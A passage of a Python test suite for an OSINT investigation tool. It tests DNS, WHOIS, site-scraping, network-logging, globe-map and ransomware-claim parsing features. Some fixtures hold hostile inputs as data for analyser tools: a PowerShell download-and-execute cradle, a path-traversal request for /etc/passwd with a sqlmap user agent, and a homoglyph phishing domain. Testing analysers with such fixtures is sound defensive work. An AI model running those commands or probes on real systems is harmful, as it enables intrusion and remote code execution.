        self.assertIn("dns.google", r["source"])

    def test_no_self_node_and_cname(self):
        recs = {"A": [], "AAAA": [], "CNAME": ["example.com.", "edge.cdn.example."], "MX": [], "NS": []}
        with mock.patch.object(dork, "dns_records", lambda d: {"domain": d, "records": recs, "exists": True, "errors": []}):
            r = dork.graph_transform("domain", "dns", "example.com")
        self.assertEqual(self.ents(r), [("domain", "edge.cdn.example", "alias of (CNAME)")])

    def test_email_domain_offline_and_mx(self):
        before = dork.net_log()["total"]
        r = dork.graph_transform("email", "domain", "Jane.Doe@Example.COM")
        self.assertEqual(self.ents(r), [("domain", "example.com", "email domain")])
        self.assertEqual(r["source"], "no lookup")
        self.assertEqual(dork.net_log()["total"], before)
        calls = []
        with mock.patch.object(dork, "dns_query", lambda n, t, cache=True: calls.append((n, t)) or {"answers": ["5 aspmx.l.google.com."]}):
            r = dork.graph_transform("email", "mx", "jane@example.com")
        self.assertEqual(calls, [("example.com", "MX")])
        self.assertEqual(self.ents(r), [("domain", "aspmx.l.google.com", "mail server (MX)")])
        self.assertIn("Invalid email", dork.graph_transform("email", "domain", "not-an-email")["error"])

    def test_whois_domain_hides_redacted_registrant(self):
        rd = {"kind": "domain", "registrar": "Example Registrar, Inc.", "registrant": "REDACTED FOR PRIVACY", "abuse": "abuse@registrar.example",
              "nameservers": ["ns1.example.net"], "events": {"registration": "1995-08-14"}, "source": "https://rdap.org/domain/example.com"}
        with mock.patch.object(dork, "rdap_lookup", lambda q: dict(rd, query=q)):
            r = dork.graph_transform("domain", "whois", "example.com")
        self.assertEqual(self.ents(r), [("org", "Example Registrar, Inc.", "registrar"), ("domain", "ns1.example.net", "name server (NS)"),
                                        ("email", "abuse@registrar.example", "abuse contact")])
        self.assertEqual(r["entities"][0]["note"], "registered 1995-08-14")
        self.assertTrue(any("hidden" in i for i in r["info"]))
        self.assertEqual(r["source"], "https://rdap.org/domain/example.com")
        with mock.patch.object(dork, "rdap_lookup", lambda q: dict(rd, registrant="Example Holdings Ltd")):
            r = dork.graph_transform("domain", "whois", "example.com")
        self.assertIn(("org", "Example Holdings Ltd", "registrant"), self.ents(r))

    def test_whois_ip_and_ptr(self):
        with mock.patch.object(dork, "rdap_lookup", lambda q: {"kind": "ip", "registrant": "EXAMPLE-NET", "abuse": "abuse@net.example",
                                                              "range": "192.0.2.0 – 192.0.2.255", "country": "US", "events": {}}):
            r = dork.graph_transform("ip", "whois", "192.0.2.7")
        self.assertEqual(self.ents(r), [("org", "EXAMPLE-NET", "network owner"), ("email", "abuse@net.example", "abuse contact")])
        self.assertIn("US", r["entities"][0]["note"])
        calls = []
        with mock.patch.object(dork, "dns_query", lambda n, t, cache=True: calls.append((n, t)) or {"answers": ["host7.example.net."]}):
            r = dork.graph_transform("ip", "ptr", "192.0.2.7")
        self.assertEqual(calls, [("7.2.0.192.in-addr.arpa", "PTR")])
        self.assertEqual(self.ents(r), [("domain", "host7.example.net", "reverse DNS (PTR)")])
        self.assertIn("Invalid IP", dork.graph_transform("ip", "ptr", "example.com")["error"])
        self.assertEqual(dork.DNS_TYPES["PTR"], 12)

    def test_subdomains_limit_and_order(self):
        subs = [{"name": f"h{i:02d}.example.com", "interesting": None, "active": False, "seen_last": "", "sources": ["crt.sh"], "last": ""}
                for i in range(44)]
        subs.append({"name": "vpn.example.com", "interesting": "vpn", "active": True, "seen_last": "", "sources": ["crt.sh", "urlscan.io"],
                     "last": "2027-01-01"})
        res = {"domain": "example.com", "total": 45, "subdomains": subs, "sources": [{"name": "crt.sh", "error": None},
               {"name": "urlscan.io", "error": None}, {"name": "RapidDNS", "error": "HTTP 503"}]}
        with mock.patch.object(dork, "subdomains", lambda d, resolve=False: res):
            r = dork.graph_transform("domain", "subs", "example.com")
        self.assertEqual(len(r["entities"]), 40)
        self.assertEqual(r["entities"][0]["label"], "vpn.example.com")
        self.assertIn("★ vpn", r["entities"][0]["note"])
        self.assertTrue(any("40 of 45" in i for i in r["info"]))
        self.assertEqual(r["source"], "crt.sh, urlscan.io")

    def test_cert(self):
        with mock.patch.object(dork, "tls_info", lambda h, allow_private=False, deep=True: {
                "ip": "203.0.113.5", "other_domains": ["example.org", "example.net"], "issuer": "Let's Encrypt / R11",
                "not_before": "2026-11-01T00:00:00", "not_after": "2027-01-30T00:00:00"}):
            r = dork.graph_transform("domain", "cert", "example.com")
        self.assertEqual(self.ents(r), [("ip", "203.0.113.5", "TLS server address"), ("domain", "example.org", "on the same TLS certificate"),
                                        ("domain", "example.net", "on the same TLS certificate")])
        self.assertTrue(r["info"][0].startswith("Certificate issued by Let's Encrypt"))

    PAGE = (b'<html><head><script async src="https://www.googletagmanager.com/gtag/js?id=G-AB12CD34EF"></script>'
            b"<script>gtag('config', 'G-AB12CD34EF'); fbq('init', '123456789012345');</script>"
            b'<script>(function(w,d,s,l,i){})(window,document,"script","dataLayer","GTM-K9X8Z7");</script></head><body>'
            b'<a href="mailto:press@acme-widgets.io">press@acme-widgets.io</a> Contact: info&#64;acme-widgets.io '
            b'<input placeholder="you@acme-widgets.io"> <script src="https://k3y@o1.ingest.sentry.io/2"></script> '
            b'<img src="logo@2x.png"> <a href="tel:+36 (1) 234-5678">call</a> <a href="tel:12">x</a>'
            b'<a href="https://twitter.com/ExampleCorp">X</a> <a href="https://twitter.com/intent/tweet?text=hi">share</a>'
            b'<a href="https://www.facebook.com/sharer/sharer.php?u=x">share</a> <a href="https://www.linkedin.com/company/example/">in</a>'
            b'<a href="https://github.com/example">gh</a> <a href="https://evil.example/page">other</a>'
            b'<ins class="adsbygoogle" data-ad-client="ca-pub-1234567890123456"></ins> UA-12345678-1</body></html>')

    def fake_follow(self, url, allow_private, timeout, verify=True):
        return [(200, url)], (200, {"Content-Type": "text/html; charset=utf-8"}, self.PAGE), url, None

    def test_site(self):
        with mock.patch.object(dork, "_wc_follow", self.fake_follow):
            r = dork.graph_transform("domain", "site", "example.com")
        got = self.ents(r)
        self.assertIn(("email", "press@acme-widgets.io", "email on the page"), got)
        self.assertIn(("email", "info@acme-widgets.io", "email on the page"), got)
        for junk in ("logo@2x.png", "you@", "sentry"): self.assertNotIn(junk, str(got))
        self.assertIn(("phone", "+3612345678", "phone link on the page"), got)
        self.assertIn(("url", "https://twitter.com/ExampleCorp", "X / Twitter profile linked"), got)
        self.assertIn(("url", "https://linkedin.com/company/example", "LinkedIn profile linked"), got)
        self.assertIn(("url", "https://github.com/example", "GitHub profile linked"), got)
        self.assertNotIn("intent", str(got)); self.assertNotIn("sharer", str(got)); self.assertNotIn("evil.example", str(got))
        for tid, what in (("G-AB12CD34EF", "Google Analytics 4 ID"), ("GTM-K9X8Z7", "Google Tag Manager ID"),
                          ("ca-pub-1234567890123456", "Google AdSense publisher ID"), ("123456789012345", "Meta (Facebook) pixel ID"),
                          ("UA-12345678-1", "Google Analytics (Universal) ID")):
            self.assertIn(("other", tid, what), got)
        self.assertEqual(sum(1 for e in got if e[1] == "G-AB12CD34EF"), 1)
        with mock.patch.object(dork, "_wc_follow", lambda *a, **k: ([], None, a[0], "Non-public address (10.0.0.1)")):
            self.assertIn("Non-public", dork.graph_transform("url", "site", "http://intranet.example/")["error"])
        self.assertIn("Only http", dork.graph_transform("url", "site", "ftp://example.com/")["error"])

    def test_site_empty_page_and_not_html(self):
        empty = lambda url, *a, **k: ([(200, url)], (200, {"Content-Type": "text/html"}, b"<html>hi</html>"), url, None)
        with mock.patch.object(dork, "_wc_follow", empty):
            r = dork.graph_transform("url", "site", "https://example.com/about")
        self.assertEqual(r["entities"], [])
        self.assertTrue(any("JavaScript" in i for i in r["info"]))
        pdf = lambda url, *a, **k: ([(200, url)], (200, {"Content-Type": "application/pdf"}, b"%PDF"), url, None)
        with mock.patch.object(dork, "_wc_follow", pdf):
            self.assertIn("Not a web page", dork.graph_transform("url", "site", "https://example.com/a.pdf")["error"])

    def test_url_host_and_user_accounts(self):
        self.assertEqual(self.ents(dork.graph_transform("url", "domain", "https://Sub.Example.com:8443/x?y=1")),
                         [("domain", "sub.example.com", "hosted on")])
        self.assertEqual(self.ents(dork.graph_transform("url", "domain", "http://192.0.2.9/login")), [("ip", "192.0.2.9", "hosted on")])
        found = [{"site": "GitHub", "url": "https://github.com/jdoe", "cat": "coding"}, {"site": "Reddit", "url": "https://www.reddit.com/user/jdoe", "cat": "social"}]
        with mock.patch.object(dork, "username_scan", lambda n: {"found": found, "checked": 550, "failed": 3, "total": 560}):
            r = dork.graph_transform("user", "accounts", "jdoe")
        self.assertEqual(self.ents(r), [("url", "https://github.com/jdoe", "account on GitHub"),
                                        ("url", "https://www.reddit.com/user/jdoe", "account on Reddit")])
        self.assertIn("Checked 550 of 560", r["info"][0]); self.assertIn("3 did not answer", r["info"][0])

    def test_unknown_and_errors(self):
        self.assertIn("Unknown transform", dork.graph_transform("person", "dns", "x")["error"])
        self.assertIn("Unknown transform", dork.graph_transform("domain", "nope", "x")["error"])
        self.assertIn("Invalid domain", dork.graph_transform("domain", "dns", "not a domain")["error"])
        self.assertIn("Empty", dork.graph_transform("domain", "dns", "  ")["error"])
        with mock.patch.object(dork, "dns_records", lambda d: {"error": "DNS is not reachable."}):
            self.assertEqual(dork.graph_transform("domain", "dns", "example.com"), {"error": "DNS is not reachable."})

    def test_route(self):
        st, ct, body, _ = dork.web_route("/api/transform?type=email&t=domain&q=" + urllib.parse.quote("a@example.com"))
        self.assertEqual(st, 200)
        self.assertEqual(json.loads(body)["entities"][0]["label"], "example.com")
        self.assertEqual(dork.web_route("/api/transform?type=email&t=bogus&q=a")[0], 400)
        self.assertEqual(dork.web_route("/api/transform?type=domain&t=dns&q=")[0], 400)
        self.assertEqual(dork.web_route("/api/transform?type=domain&t=dns&q=not+a+domain")[0], 400)
        with mock.patch.object(dork, "dns_records", lambda d: {"error": "DNS is not reachable."}):
            st, _, body, _ = dork.web_route("/api/transform?type=domain&t=dns&q=example.com")
        self.assertEqual((st, json.loads(body)["error"]), (502, "DNS is not reachable."))
        self.assertIn("/api/transform", dork._HEAVY_ROUTES)

    def test_page_has_the_same_transforms(self):
        page = dork.web_route("/")[2].decode()
        self.assertNotIn("__G_TRANSFORMS__", page)
        m = re.search(r"const G_TRANSFORMS = (\{.*?\});", page)
        self.assertIsNotNone(m)
        js = json.loads(m.group(1))
        self.assertEqual({k: [t[0] for t in v] for k, v in js.items()},
                         {k: [t[0] for t in v] for k, v in dork.GRAPH_TRANSFORMS.items()})
        for k, v in js.items():
            self.assertIn(k, re.search(r"const G_TYPES = \{(.*?)\};", page, re.S).group(1))
        for s in ("function gTransform", "/api/transform?type=", "Relationship graph (transforms)"):
            self.assertIn(s, page)

    def test_cli(self):
        out = io.StringIO()
        with mock.patch.object(sys, "argv", ["dork.py", "--transform", "email", "domain", "a@example.com"]), redirect_stdout(out):
            code = dork.cli_main()
        dork.CLI_MODE = False
        self.assertEqual(code, 0)
        self.assertIn("example.com", out.getvalue())
        out = io.StringIO()
        with mock.patch.object(sys, "argv", ["dork.py", "--transform", "domain"]), redirect_stdout(out), redirect_stderr(io.StringIO()):
            code = dork.cli_main()
        dork.CLI_MODE = False
        self.assertEqual(code, 1)


class TestNetLog(unittest.TestCase):
    """Network transparency: every outbound connection is logged at the runtime level, and the
    tools listed as offline on the Privacy & network page really make zero connections."""

    @classmethod
    def setUpClass(cls):
        dork._net_install()

    def test_install_is_idempotent(self):
        self.assertFalse(dork._net_install())
        self.assertTrue(dork.net_log()["logging"])

    def test_local_connection_is_logged(self):
        import socket
        srv = socket.socket()
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        port = srv.getsockname()[1]
        try:
            dork._net_tool("/api/test-netlog")
            before = dork.net_log()["total"]
            socket.create_connection(("127.0.0.1", port), timeout=5).close()
            log = dork.net_log()
            self.assertEqual(log["total"], before + 1)
            r = log["recent"][0]
            self.assertEqual((r["ip"], r["port"], r["tool"]), ("127.0.0.1", port, "/api/test-netlog"))
            self.assertTrue(any(h["host"] == "127.0.0.1" and port in h["ports"] for h in log["hosts"]))
        finally:
            dork._net_tool(None)
            srv.close()

    def test_proxy_attribution_needs_matching_port(self):
        import time
        with mock.patch.dict(dork._NET_STATE, proxies=frozenset({("127.0.0.1", 3128)})):
            now = time.time()
            dork._NET_CTX.url = ("api.example.org", now)
            dork._NET_CTX.host = ("127.0.0.1", now)
            dork._net_audit("socket.connect", (None, ("127.0.0.1", 3128)))     # the proxied request
            r = dork.net_log()["recent"][0]
            self.assertEqual((r["host"], r["via"]), ("api.example.org", "127.0.0.1"))
            dork._NET_CTX.host = ("127.0.0.1", now)
            dork._net_audit("socket.connect", (None, ("127.0.0.1", 9999)))     # a direct local connection
            r = dork.net_log()["recent"][0]
            self.assertEqual((r["host"], r["via"]), ("127.0.0.1", None))
            dork._NET_CTX.host = None
            dork._net_audit("socket.connect", (None, ("192.0.2.9", 80)))       # raw connect, no lookup
            self.assertEqual(dork.net_log()["recent"][0]["host"], "192.0.2.9")
        dork._NET_CTX.url = dork._NET_CTX.host = None

    def test_host_table_keeps_newest_when_full(self):
        import time
        with mock.patch.dict(dork._NET_HOSTS, clear=True), mock.patch.object(dork, "_NET_MAX_HOSTS", 3):
            dork._NET_HOSTS.update({f"old{i}.example": {"host": f"old{i}.example", "ips": set(), "ports": set(), "tools": set(),
                                    "via": set(), "count": 1, "first": i, "last": i} for i in range(3)})
            ev = dork._NET_STATE["evicted"]
            dork._NET_CTX.host = ("new.example", time.time())
            dork._net_audit("socket.connect", (None, ("192.0.2.7", 443)))
            self.assertIn("new.example", dork._NET_HOSTS)
            self.assertNotIn("old0.example", dork._NET_HOSTS, "the host seen longest ago goes")
            self.assertEqual(len(dork._NET_HOSTS), 3)
            self.assertEqual(dork._NET_STATE["evicted"], ev + 1)
        dork._NET_CTX.host = None

    def test_routes_and_clear(self):
        import json as _json
        st, ct, body, _ = dork.web_route("/api/netlog")
        self.assertEqual(st, 200)
        log = _json.loads(body)
        for k in ("logging", "since", "total", "hosts", "recent", "csp"):
            self.assertIn(k, log)
        self.assertIn("connect-src 'self'", log["csp"])
        self.assertNotIn("{nonce}", log["csp"])
        st, ct, body, _ = dork.web_route_post("/api/netlog-clear", b"")
        self.assertEqual(st, 200)
        log = _json.loads(body)
        self.assertEqual((log["total"], log["hosts"], log["recent"]), (0, [], []))

    # Every tool named in the page's "never touches the network" list must be covered here.
    OFFLINE_GET = {
        "hash": "/api/hash?text=hello", "encode": "/api/encode?text=hello", "decode": "/api/decode?text=aGVsbG8%3D",
        "time": "/api/time?q=1700000000",
        "iocs": "/api/iocs?text=" + urllib.parse.quote("1.2.3.4 evil.com http://x.io/a d41d8cd98f00b204e9800998ecf8427e"),
        "psdeobf": "/api/psdeobf?text=" + urllib.parse.quote("IEX (New-Object Net.WebClient).DownloadString('http://x')"),
        "hunt": "/api/hunt?q=evil.com",
        "weblog": "/api/weblog?text=" + urllib.parse.quote(
            '1.2.3.4 - - [10/Oct/2026:13:55:36 +0000] "GET /../../etc/passwd HTTP/1.1" 404 0 "-" "sqlmap"'),
        "textinspect": "/api/textinspect?text=" + urllib.parse.quote("p\u0430ypal\u200b"),
        "puzzle": "/api/puzzle?text=Uryyb+jbeyq", "runes": "/api/runes?text=" + urllib.parse.quote("\u16a0\u16a2\u16a6"),
        "useragent": "/api/useragent?q=" + urllib.parse.quote("Mozilla/5.0 (Windows NT 10.0; Win64; x64)"),
        "iban": "/api/iban?q=DE89370400440532013000", "crypto": "/api/crypto?q=1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa",
        "typo": "/api/typo?domain=example.com", "phone": "/api/phone?q=" + urllib.parse.quote("+36301234567"),
        "ip": "/api/ip?q=10.0.0.0/24", "url": "/api/url?u=" + urllib.parse.quote("hxxps://login-paypal[.]secure.xyz/"),
        "mailheaders": "/api/mailheaders?text=" + urllib.parse.quote(
            "Received: from a by b; Mon, 1 Jan 2026 00:00:00 +0000\nFrom: x@y.com"),
        "sun": "/api/sun?lat=47.5&lon=19.04&date=2026-06-21", "idtime": "/api/idtime?q=1234567890123456789",
        "geo": "/api/geo?q=" + urllib.parse.quote("47.4979, 19.0402"),
        "lint": "/api/lint?q=" + urllib.parse.quote("site:example.com filetype:pdf"),
        "build": "/api/build?domain=example.com", "dorks": "/api/dorks?target=example.com",
        "recon": "/api/recon?domain=example.com", "globe-data": "/api/globe-data",
        "transform-offline": "/api/transform?type=url&t=domain&q=" + urllib.parse.quote("https://example.com/a"),
    }

    def _offline_posts(self):
        import struct
        rules = b'rule Mz { condition: uint16(0) == 0x5A4D }'
        return {
            "pe": TestPE.make_pe(), "lnk": TestLnk.make_lnk(), "pcap": TestPcap.make_pcap(),
            "document": TestDocument.make_pdf(), "sqlite": TestSqlite.make_db("chrome"),
            "regf": TestRegf.make_hive(), "yara": struct.pack("<I", len(rules)) + rules + b"MZ\x90\x00",
            "evtx": _build_evtx_fixture(),
            "social": "author,reply_to,text,time\nanna,ben,hi ben,1700000000\nben,anna,hi anna,1700000060\n".encode(),
        }

    def test_offline_tools_make_no_connections(self):
        for name, path in self.OFFLINE_GET.items():
            with self.subTest(tool=name):
                before = dork.net_log()["total"]
                st = dork.web_route(path)[0]
                self.assertEqual(st, 200, path)
                self.assertEqual(dork.net_log()["total"], before, f"{name} opened a network connection")
        for name, body in self._offline_posts().items():
            with self.subTest(tool=name):
                before = dork.net_log()["total"]
                st = dork.web_route_post("/api/" + name, body)[0]
                self.assertEqual(st, 200, name)
                self.assertEqual(dork.net_log()["total"], before, f"{name} opened a network connection")

    def test_page_offline_list_is_covered_by_test(self):
        page = dork.web_route("/")[2].decode()
        listed = set(re.findall(r'data-offline="([a-z-]+)"', page))
        proven = set(self.OFFLINE_GET) | set(self._offline_posts())
        self.assertTrue(listed, "offline list is empty")
        self.assertLessEqual(listed, proven, f"listed but not proven offline: {sorted(listed - proven)}")

    def test_page_has_privacy_tab_and_open_source_notice(self):
        page = dork.web_route("/")[2].decode()
        for s in ('data-tab="privacy"', 'id="tab-privacy"', "function loadNetlog",
                  "/api/netlog", "/api/netlog-clear", "github.com/kicsiafaszom6-tech/osint-dork-generator", "MIT"):
            self.assertIn(s, page)


def _globe_countries():
    """Decode GLOBE_DATA exactly like the page does (zigzag-varint deltas, restarting per ring)."""
    import base64, json as _json
    d = _json.loads(dork.GLOBE_DATA)
    buf, i, out = base64.b64decode(d["p"]), 0, {}

    def rd():
        nonlocal i
        r = s = 0
        while True:
            b = buf[i]; i += 1
            r |= (b & 127) << s; s += 7
            if not b & 128: break
        return -((r + 1) >> 1) if r & 1 else r >> 1
    for name, iso, lx, ly, lens, *_a3 in d["c"]:
        rings = []
        for n in lens:
            x = y = 0; ring = []
            for _ in range(n):
                x += rd(); y += rd(); ring.append((x / d["q"], y / d["q"]))
            rings.append(ring)
        out[name] = (iso, lx, ly, rings)
    assert i == len(buf), "trailing bytes in GLOBE_DATA"
    return out


def _globe_towns():
    """Decode the populated places (GLOBE_DATA["t"]) like the page: (dlon, dlat) zigzag varints, a class byte (+64 =
    capital), the population as a zigzag varint; the names, in the same order, joined with "|" in "m"."""
    import base64, json as _json
    t = _json.loads(dork.GLOBE_DATA)["t"]
    buf, i, x, y, out = base64.b64decode(t["p"]), 0, 0, 0, []

    def rd():
        nonlocal i
        r = s = 0
        while True:
            b = buf[i]; i += 1
            r |= (b & 127) << s; s += 7
            if not b & 128: break
        return -((r + 1) >> 1) if r & 1 else r >> 1
    while i < len(buf):
        x += rd(); y += rd(); c = buf[i]; i += 1
        out.append((x / t["q"], y / t["q"], c & 63, bool(c & 64), rd()))
    return out, t["m"].split("|"), t["q"]


def _inside(rings, lon, lat):
    hit = False
    for r in rings:
        for k in range(len(r)):
            (x1, y1), (x2, y2) = r[k], r[(k + 1) % len(r)]
            if (y1 > lat) != (y2 > lat) and lon < x1 + (lat - y1) / (y2 - y1) * (x2 - x1): hit = not hit
    return hit


class TestGlobe(unittest.TestCase):
    """The built-in world map and the globe's opt-in live layers (parsers tested on recorded-shape fixtures)."""

    @classmethod
    def setUpClass(cls):
        cls.c = _globe_countries()

    def test_map_decodes_and_places_cities(self):
        self.assertGreaterEqual(len(self.c), 240)
        for name, lon, lat in (("Hungary", 19.0402, 47.4979), ("Japan", 139.6503, 35.6762), ("Brazil", -46.6333, -23.5505),
                               ("Australia", 151.2093, -33.8688), ("Malta", 14.403, 35.886)):
            self.assertTrue(_inside(self.c[name][3], lon, lat), name)
        self.assertFalse(any(_inside(v[3], -30.0, 0.0) for v in self.c.values()), "mid-Atlantic must be ocean")
        iso, lx, ly, rings = self.c["Hungary"]
        self.assertEqual(iso, "HU")
        self.assertTrue(_inside(rings, lx, ly), "label point lies inside the country")

    def test_city_lights_data(self):
        import math
        towns, names, q = _globe_towns()
        self.assertEqual(q, 100)                                                  # positions to 0.01 degree
        self.assertGreater(len(towns), 7000)
        self.assertEqual(len(names), len(towns))                                  # every place has its name
        self.assertTrue(all(names))
        self.assertTrue(all(-180 <= lo <= 180 and -90 <= la <= 90 and 0 <= c <= 63 and pop > 0 for lo, la, c, cap, pop in towns))
        self.assertTrue(all(c == max(0, min(63, round((math.log10(max(pop, 1000)) - 3) * 13))) for lo, la, c, cap, pop in towns))
        by = {}
        for k, n in enumerate(names):
            if n not in by or towns[k][4] > towns[by[n]][4]: by[n] = k
        for city, lon, lat, cap in (("Budapest", 19.08, 47.5, True), ("Tokyo", 139.75, 35.69, True), ("New York", -74.0, 40.72, False),
                                    ("São Paulo", -46.63, -23.56, False), ("Canberra", 149.13, -35.28, True), ("Eger", 20.38, 47.9, False),
                                    ("Vaduz", 9.52, 47.13, True)):
            lo, la, c, cp, pop = towns[by[city]]
            self.assertAlmostEqual(lo, lon, delta=.011, msg=city); self.assertAlmostEqual(la, lat, delta=.011, msg=city)
            self.assertEqual(cp, cap, city)
        self.assertEqual(towns[by["Budapest"]][4], 1679000)
        self.assertGreaterEqual(sum(t[3] for t in towns), 190)                    # capitals are flagged
        self.assertTrue(_inside(self.c["Hungary"][3], *towns[by["Budapest"]][:2]))      # and the dot lies inside Hungary

    def test_build_tool_embeds_text_safely(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location("build_globe_data", os.path.join(ROOT, "tools", "build_globe_data.py"))
        tool = importlib.util.module_from_spec(spec); spec.loader.exec_module(tool)
        text = '{"n":[["São Paulo",1],["Côte d\'Ivoire \\ \\\" end",2]],"p":"' + "A" * 500 + '"}'
        for width in (7, 8, 9, 118):
            ns = {}
            exec(tool.python_block(text, width), ns)
            self.assertEqual(ns["GLOBE_DATA"], text, width)

    def test_alpha3_codes(self):
        a3 = dork._globe_a3()
        self.assertEqual((a3["HUN"], a3["USA"], a3["FRA"], a3["NOR"], a3["XKX"]), ("Hungary", "United States of America", "France", "Norway", "Kosovo"))
        self.assertGreaterEqual(len(a3), 235)
        self.assertTrue(all(len(k) == 3 and k.isupper() for k in a3))

    def test_iso_codes(self):
        isos = dork._globe_isos()
        for cc in ("HU", "US", "GB", "FR", "NO", "SG", "MT", "DE", "JP"):
            self.assertIn(cc, isos)

    def test_route_globe_data(self):
        import json as _json
        st, ct, body, h = dork.web_route("/api/globe-data")
        self.assertEqual(st, 200)
        self.assertIn("max-age", h["Cache-Control"])
        self.assertEqual(len(_json.loads(body)["c"]), len(self.c))

    def test_usgs_quakes(self):
        import json as _json
        feed = {"metadata": {"generated": 1766030400000}, "features": [
            {"properties": {"mag": 4.6, "place": "10 km S of Somewhere", "time": 1766026800000, "status": "reviewed",
                            "tsunami": 0, "alert": None, "url": "https://earthquake.usgs.gov/earthquakes/eventpage/us1"},
             "geometry": {"type": "Point", "coordinates": [142.5, 38.1, 35.2]}},
            {"properties": {"mag": 6.1, "place": "Off the coast", "time": 1766027800000, "status": "automatic",
                            "tsunami": 1, "alert": "yellow", "url": "https://evil.example/phish"},
             "geometry": {"type": "Point", "coordinates": [-72.0, -33.0, 10.0]}},
            {"properties": {"mag": 3.0}, "geometry": {"type": "Point", "coordinates": [999, 0, 0]}},
            {"properties": None, "geometry": None}]}
        seen = []
        r = dork.usgs_quakes("2.5_day", _get=lambda url, **k: (seen.append(url), (_json.dumps(feed).encode(), None))[1])
        self.assertEqual(seen, ["https://earthquake.usgs.gov/earthquakes/feed/v1.0/summary/2.5_day.geojson"])
        self.assertEqual(r["count"], 2)
        q = r["quakes"][0]
        self.assertEqual((q["mag"], q["lat"], q["lon"], q["tsunami"], q["status"]), (6.1, -33.0, -72.0, True, "automatic"))
        self.assertIsNone(q["url"], "only USGS links are passed through")
        self.assertEqual(r["quakes"][1]["url"], "https://earthquake.usgs.gov/earthquakes/eventpage/us1")
        self.assertEqual(r["generated"], "2025-12-18T04:00:00Z")
        self.assertIn("error", dork.usgs_quakes("all_ever"))
        self.assertIn("error", dork.usgs_quakes("2.5_day", _get=lambda url, **k: (None, "blocked")))
        self.assertIn("error", dork.usgs_quakes("2.5_day", _get=lambda url, **k: (b"<html>", None)))

    def test_ioda_outages(self):
        import json as _json
        now = 1766030400
        data = {"data": [
            {"location": "country/IR", "location_name": "Iran", "start": now - 7200, "duration": 3600, "score": 120000},
            {"location": "country/IR", "location_name": "Iran", "start": now - 5000, "duration": 600, "score": 9000},
            {"location": "country/VE", "location_name": "Venezuela", "start": now - 1800, "duration": 4000, "score": 30000},
            {"location": "country/DE", "location_name": "Germany", "start": now - 3600, "duration": 600, "score": 800},
            {"location": "country/XX", "location_name": "Nowhere", "start": now - 3600, "duration": 600, "score": 90000},
            {"location": "country/SY", "location_name": "Syria", "start": now - 10 * 86400, "duration": 900000, "score": 99999},
            {"bad": True}]}
        seen = []
        r = dork.ioda_outages(24, _get=lambda url, **k: (seen.append(url), (_json.dumps(data).encode(), None))[1], _now=now)
        self.assertIn("entityType=country", seen[0])
        self.assertEqual([o["country"] for o in r["outages"]], ["IR", "VE"])
        ir, ve = r["outages"]
        self.assertEqual((ir["score"], ir["minutes"]), (120000, 60))
        self.assertIsNotNone(ir["end"])
        self.assertIsNone(ve["end"], "still running at the end of the window")
        self.assertEqual(ir["url"], "https://ioda.inetintel.cc.gatech.edu/country/IR")

    def test_ransomlook_claims(self):
        import json as _json
        posts = [{"post_title": "acme-gmbh.de", "group_name": "lockbit3", "discovered": "2026-12-17 10:11:12.123"},
                 {"post_title": "Widgets Ltd", "group_name": "akira", "discovered": "2026-12-17 09:00:00"},
                 {"post_title": "startup.io", "group_name": "play", "discovered": "2026-12-16 08:00:00"},
                 {"post_title": "shop.co.uk", "group_name": "akira", "discovered": "2026-12-16 07:00:00"},
                 {"post_title": "ab", "group_name": "x"}, {"post_title": "x.zz", "group_name": "qilin"}, "junk"]
        r = dork.ransomlook_recent(_get=lambda url, **k: (_json.dumps(posts).encode(), None))
        by = {c["victim"]: c for c in r["claims"]}
        self.assertEqual(by["acme-gmbh.de"]["country"], "DE")
        self.assertEqual(by["shop.co.uk"]["country"], "GB")
        self.assertIsNone(by["startup.io"]["country"], ".io is not used as a country")
        self.assertIsNone(by["Widgets Ltd"]["domain"])
        self.assertIsNone(by["x.zz"]["country"])
        self.assertNotIn("ab", by)
        self.assertEqual(r["placed"], 2)
        self.assertEqual(by["acme-gmbh.de"]["discovered"], "2026-12-17 10:11:12")
        self.assertEqual(by["acme-gmbh.de"]["url"], "https://www.ransomlook.io/group/lockbit3")
        self.assertIn("error", dork.ransomlook_recent(_get=lambda url, **k: (b'{"not": "a list"}', None)))

    def test_claim_placement_uses_only_what_the_post_says(self):
        # shapes taken from real RansomLook posts (Dec 2026); the last group must stay unplaced
        isos = dork._globe_isos()
        place = lambda title, desc="": dork._place_claim(title, desc, isos)[:2]
        self.assertEqual(place("Union Gap School District", "Country: United States | Employees: 200"),
                         ("US", "the post's Country field"))
        self.assertEqual(place("U*** F***", "Website: u*******.c** | Location: India | Revenue: 11M"),
                         ("IN", "the post's Location field"))
        self.assertEqual(place("x", "Location: Austin, Texas, USA")[0], "US")
        self.assertEqual(place("Prima Assicurazioni", "direct insurance · Italy")[0], "IT")
        self.assertEqual(place("Digitec Galaxus", "a Swiss online store specializing in electronics"),
                         ("CH", 'the post\'s own words ("a Swiss")'))
        self.assertEqual(place("Pepsi", "A Philippine-based Pepsi-Cola Manufacturing company")[0], "PH")
        self.assertEqual(place("x", "UK-based retailer")[0], "GB")
        self.assertEqual(place("x", "Website: https://shop.example.co.uk/ | Revenue"), ("GB", "the .uk domain"))
        self.assertEqual(place("x", "Country: Georgia")[0], "GE", "an explicit Country field is trusted")
        for desc in ("Location: Atlanta, Georgia", "Location: Muntinlupa City", "The Latin American unit",
                     "A New Jersey firm", "The Company provides", "based in Dallas and Fort Worth, Texas",
                     "Data is being prepared for publication.", "Banking"):
            self.assertEqual(place("x", desc), (None, None), desc)
        self.assertEqual(place("startup.io"), (None, None))
        self.assertEqual(dork._place_claim("x", "Website : pwxsolutions.com Revenue", isos)[2], "pwxsolutions.com")

    def test_taiwan_has_its_iso_code(self):
        self.assertIn("TW", dork._globe_isos())
        self.assertNotIn("CN-TW", dork.GLOBE_DATA)

    def test_live_routes(self):
        import json as _json
        with mock.patch.object(dork, "_http_get", return_value=(b'{"features": []}', None)):
            st, ct, body, _ = dork.web_route("/api/quakes?feed=4.5_week")
            self.assertEqual(st, 200)
            self.assertEqual(_json.loads(body)["feed"], "4.5_week")
        self.assertEqual(dork.web_route("/api/quakes?feed=nope")[0], 400)
        with mock.patch.object(dork, "_http_get", return_value=(None, "The service is down")):
            for route in ("/api/quakes", "/api/outages", "/api/claims"):
                st, ct, body, _ = dork.web_route(route)
                self.assertEqual(st, 502, route)
                self.assertIn("down", _json.loads(body)["error"])

    def test_page_has_globe(self):
        page = dork.web_route("/")[2].decode()
